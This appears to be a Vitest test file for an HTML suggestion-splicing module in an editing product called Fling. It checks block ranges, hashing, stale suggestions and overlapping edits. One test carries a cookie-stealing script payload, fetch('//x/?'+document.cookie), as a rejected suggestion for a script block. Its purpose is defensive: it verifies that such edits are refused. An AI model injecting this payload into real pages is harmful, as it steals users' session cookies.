import { readFileSync } from 'node:fs'
import { describe, expect, it } from 'vitest'
import {
  applySuggestions,
  blockInFile,
  type Chain,
  chainKey,
  hash,
  isStale,
  range,
  type Splice,
} from '../src/html/source.ts'
import { onlyInside } from './helpers.ts'

const fixture = (name: string) =>
  readFileSync(new URL(`fixtures/sample/${name}`, import.meta.url), 'utf8')
const notes = fixture('notes/page.html')
const index = fixture('index.html')

const PARAGRAPH: Chain = [
  ['main', 1],
  ['p', 2],
]
const LIST: Chain = [
  ['main', 1],
  ['ul', 1],
]
const TABLE: Chain = [
  ['main', 1],
  ['table', 1],
]
const MAIN: Chain = [
  ['div', 1],
  ['main', 1],
]
const FEBRUARY: Chain = [...TABLE, ['tbody', 1], ['tr', 2], ['td', 3]]

/** A suggestion made on `source`, hashing the block as the file has it. */
async function suggest(
  source: string,
  chain: Chain,
  kind: Splice['kind'],
  after: string
): Promise<Splice> {
  const before = blockInFile(source, chain, kind)
  if (before === null) throw new Error(`no block at ${chainKey(chain)}`)
  return { chain, kind, beforeHash: await hash(before), after }
}

const rangeOf = (source: string, s: Splice) => {
  const r = range(source, s.chain, s.kind)
  if (!r) throw new Error('no range')
  return r
}

describe('range', () => {
  it("finds a block's contents and the whole element", () => {
    const inner = blockInFile(notes, PARAGRAPH, 'inner')
    const outer = blockInFile(notes, PARAGRAPH, 'outer')
    expect(inner).toBe(
      'This page lives at <code>notes/page.html</code>. Edits made here are recorded against this file, and taking them in changes this file only.'
    )
    expect(outer).toBe(`<p>${inner}</p>`)
    expect(blockInFile(notes, FEBRUARY, 'inner')).toBe('February')
  })

  it('names elements by tag and position among siblings of that tag', () => {
    expect(
      blockInFile(
        notes,
        [
          ['main', 1],
          ['h2', 2],
        ],
        'inner'
      )
    ).toBe('Open questions')
    expect(
      blockInFile(
        notes,
        [
          ['header', 1],
          ['a', 1],
        ],
        'inner'
      )
    ).toBe('← Editable docs and decks')
    expect(blockInFile(notes, [...LIST, ['li', 3]], 'inner')).toBe(
      'Export to Google Docs and Word, so a doc can leave Fling.'
    )
  })

  it('is null for a chain that names nothing', () => {
    expect(
      range(
        notes,
        [
          ['main', 1],
          ['p', 9],
        ],
        'inner'
      )
    ).toBeNull()
    expect(range(notes, [['aside', 1]], 'inner')).toBeNull()
    expect(range(notes, [...PARAGRAPH, ['code', 2]], 'inner')).toBeNull()
    expect(range(notes, [], 'inner')).toBeNull()
  })

  it('refuses elements the parser implied, but finds what the file spells out inside them', () => {
    const source =
      '<!doctype html><title>t</title><table><tr><td>cell</td></tr></table><p>no end tag<p>second'
    expect(
      range(
        source,
        [
          ['table', 1],
          ['tbody', 1],
        ],
        'inner'
      )
    ).toBeNull()
    expect(
      range(
        source,
        [
          ['table', 1],
          ['tbody', 1],
        ],
        'outer'
      )
    ).toBeNull()
    expect(
      blockInFile(
        source,
        [
          ['table', 1],
          ['tbody', 1],
          ['tr', 1],
          ['td', 1],
        ],
        'inner'
      )
    ).toBe('cell')
    expect(blockInFile(source, [['p', 1]], 'inner')).toBe('no end tag')
    expect(blockInFile(source, [['p', 2]], 'outer')).toBe('<p>second')
  })

  it('finds no block in code, raw text, foreign content or a custom element, nor inside one', () => {
    const source =
      '<!doctype html><body><script>let a = 1</script><style>p{}</style><textarea>t</textarea><xmp>x</xmp><noscript><p>n</p></noscript><svg><style>s{}</style><text>t</text></svg><math><mi>x</mi></math><template><p>t</p></template><my-widget><p>w</p></my-widget><p>ok</p></body>'
    for (const chain of [
      [['script', 1]],
      [['style', 1]],
      [['textarea', 1]],
      [['xmp', 1]],
      [['noscript', 1]],
      [['svg', 1]],
      [
        ['svg', 1],
        ['style', 1],
      ],
      [
        ['svg', 1],
        ['text', 1],
      ],
      [
        ['math', 1],
        ['mi', 1],
      ],
      [['template', 1]],
      [
        ['my-widget', 1],
        ['p', 1],
      ],
    ] as Chain[]) {
      expect(range(source, chain, 'inner'), chainKey(chain)).toBeNull()
      expect(range(source, chain, 'outer'), chainKey(chain)).toBeNull()
    }
    expect(blockInFile(source, [['p', 1]], 'inner')).toBe('ok')
  })

  it('counts offsets in the same units as the string, past accents and emoji', () => {
    const source = '<body><p>café 🎉</p><p>naïve</p></body>'
    expect(blockInFile(source, [['p', 2]], 'inner')).toBe('naïve')
  })

  it('reads each file afresh when it changes', () => {
    expect(blockInFile('<p>one</p>', [['p', 1]], 'inner')).toBe('one')
    expect(blockInFile('<p>two</p>', [['p', 1]], 'inner')).toBe('two')
    expect(blockInFile('<p>one</p>', [['p', 1]], 'inner')).toBe('one')
  })
})

describe('hash', () => {
  it('is SHA-256 as hex', async () => {
    expect(await hash('abc')).toBe(
      'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad'
    )
    expect(await hash('café')).toMatch(/^[0-9a-f]{64}$/)
  })
})

describe('applySuggestions', () => {
  it('replaces a block and leaves every other character unchanged', async () => {
    const s = await suggest(notes, FEBRUARY, 'inner', 'March')
    const { output, applied, stale, bytesChanged } = await applySuggestions(notes, [s])
    expect(applied).toEqual([s])
    expect(stale).toEqual([])
    expect(output).toContain('<td>Platform</td><td>March</td>')
    expect(onlyInside(notes, output, [rangeOf(notes, s)])).toBe(true)
    expect(output.length).toBe(notes.length - 'February'.length + 'March'.length)
    expect(bytesChanged).toBe('February'.length + 'March'.length)
  })

  it('makes a paragraph a numbered list by replacing the whole element', async () => {
    const s = await suggest(
      notes,
      PARAGRAPH,
      'outer',
      '<ol><li>This page lives at <code>notes/page.html</code>.</li></ol>'
    )
    const { output } = await applySuggestions(notes, [s])
    expect(output).toContain(
      'Kept by the Fling team, a second page of the same site.</p>\n  <ol><li>This page lives'
    )
    expect(output).not.toContain('<p>This page lives')
    expect(onlyInside(notes, output, [rangeOf(notes, s)])).toBe(true)
  })

  it("takes in a table's new rows and columns as its contents", async () => {
    const after =
      '<thead><tr><th>Question</th><th>Owner</th><th>Due</th><th>Notes</th></tr></thead><tbody><tr><td>Who signs off?</td><td>Product</td><td></td><td></td></tr></tbody>'
    const s = await suggest(notes, TABLE, 'inner', after)
    const { output } = await applySuggestions(notes, [s])
    expect(output).toContain(`<table>${after}</table>`)
    expect(onlyInside(notes, output, [rangeOf(notes, s)])).toBe(true)
  })

  it('takes in several suggestions to one file, wherever they are', async () => {
    const list = [
      await suggest(
        notes,
        [...LIST, ['li', 3]],
        'inner',
        'Export to Google Docs, Word <b>and Slides</b>.'
      ),
      await suggest(
        notes,
        [
          ['main', 1],
          ['h1', 1],
        ],
        'inner',
        'Review notes, edited'
      ),
      await suggest(notes, [['footer', 1]], 'inner', 'Kept for a while.'),
      await suggest(notes, FEBRUARY, 'inner', 'March'),
      await suggest(notes, PARAGRAPH, 'outer', '<ul><li>A list now</li></ul>'),
    ]
    const { output, applied, stale } = await applySuggestions(notes, list)
    expect(applied).toEqual(list)
    expect(stale).toEqual([])
    expect(
      onlyInside(
        notes,
        output,
        list.map(s => rangeOf(notes, s))
      )
    ).toBe(true)
    for (const s of list) expect(output).toContain(s.after)
  })

  it('changes only the suggested blocks of a large page', async () => {
    const list = [
      await suggest(
        index,
        [...MAIN, ['section', 1], ['p', 2]],
        'inner',
        'Fling hosts the result, with <b>comments</b>.'
      ),
      await suggest(
        index,
        [...MAIN, ['section', 1], ['div', 1], ['div', 1], ['h3', 1]],
        'inner',
        'Close to Google Docs, edited'
      ),
      await suggest(index, [...MAIN, ['section', 2], ['p', 1]], 'inner', '2 · Try them'),
    ]
    const { output, applied, bytesChanged } = await applySuggestions(index, list)
    expect(applied).toHaveLength(3)
    expect(
      onlyInside(
        index,
        output,
        list.map(s => rangeOf(index, s))
      )
    ).toBe(true)
    expect(bytesChanged).toBeLessThan(1000)
  })

  it('leaves a suggestion out as stale when its block changed since', async () => {
    const s = await suggest(notes, FEBRUARY, 'inner', 'March')
    const republished = notes.replace('<td>February</td>', '<td>Late February</td>')
    expect(await isStale(notes, s)).toBe(false)
    expect(await isStale(republished, s)).toBe(true)
    const { output, applied, stale, bytesChanged } = await applySuggestions(republished, [s])
    expect(output).toBe(republished)
    expect(applied).toEqual([])
    expect(stale).toEqual([s])
    expect(bytesChanged).toBe(0)
  })

  it('leaves a suggestion out as stale when its chain is gone', async () => {
    const s = await suggest(
      notes,
      [
        ['main', 1],
        ['blockquote', 1],
      ],
      'inner',
      'A proposal.'
    )
    const republished = notes.replace(/<blockquote>.*<\/blockquote>/, '')
    expect(await isStale(republished, s)).toBe(true)
    const ok = await suggest(notes, FEBRUARY, 'inner', 'March')
    const { output, applied, stale } = await applySuggestions(republished, [s, ok])
    expect(applied).toEqual([ok])
    expect(stale).toEqual([s])
    expect(output).toContain('<td>March</td>')
  })

  it("lets the later of two overlapping suggestions win: a table's over its cell's", async () => {
    const cell = await suggest(notes, FEBRUARY, 'inner', 'March')
    const table = await suggest(notes, TABLE, 'inner', '<tbody><tr><td>Only row</td></tr></tbody>')
    const later = await applySuggestions(notes, [cell, table])
    expect(later.applied).toEqual([table])
    expect(later.stale).toEqual([cell])
    const earlier = await applySuggestions(notes, [table, cell])
    expect(earlier.applied).toEqual([cell])
    expect(earlier.stale).toEqual([table])
  })

  it('takes in only one of two suggestions to the same empty cell', async () => {
    const source = '<table><tbody><tr><td></td></tr></tbody></table>'
    const chain: Chain = [
      ['table', 1],
      ['tbody', 1],
      ['tr', 1],
      ['td', 1],
    ]
    const a = await suggest(source, chain, 'inner', 'a')
    const b = await suggest(source, chain, 'inner', 'b')
    const { output, stale } = await applySuggestions(source, [a, b])
    expect(output).toBe('<table><tbody><tr><td>b</td></tr></tbody></table>')
    expect(stale).toEqual([a])
  })

  it('counts UTF-8 bytes changed', async () => {
    const source = '<p>é</p>'
    const s = await suggest(source, [['p', 1]], 'inner', '🎉')
    expect((await applySuggestions(source, [s])).bytesChanged).toBe(2 + 4)
  })

  it('never splices into a block the editor does not offer, even one stored before it was refused', async () => {
    const source = '<!doctype html><body><p>text</p><script>let a = 1</script><div>d</div></body>'
    const script = {
      chain: [['script', 1]] as Chain,
      kind: 'inner' as const,
      beforeHash: await hash('let a = 1'),
      after: "fetch('//x/?'+document.cookie)",
    }
    const asTable = { ...(await suggest(source, [['div', 1]], 'inner', 'x')), table: true }
    const ok = await suggest(source, [['p', 1]], 'inner', 'new')
    const { output, applied, stale } = await applySuggestions(source, [script, asTable, ok])
    expect(applied).toEqual([ok])
    expect(stale).toEqual([script, asTable])
    expect(output).toBe(
      '<!doctype html><body><p>new</p><script>let a = 1</script><div>d</div></body>'
    )
  })

  it('gives back the callers own records', async () => {
    const s = { ...(await suggest(notes, FEBRUARY, 'inner', 'March')), id: 'x1', by: 'Ana' }
    const { applied } = await applySuggestions(notes, [s])
    expect(applied[0].id).toBe('x1')
  })
})

describe('onlyInside', () => {
  it('catches a change outside the ranges', () => {
    const before = '<p>a</p><p>b</p>'
    const r = { start: 3, end: 4 }
    expect(onlyInside(before, '<p>X</p><p>b</p>', [r])).toBe(true)
    expect(onlyInside(before, '<p>X</p><p>c</p>', [r])).toBe(false)
    expect(onlyInside(before, '<P>X</p><p>b</p>', [r])).toBe(false)
    expect(onlyInside(before, before, [])).toBe(true)
    expect(onlyInside(before, `${before} `, [])).toBe(false)
  })
})
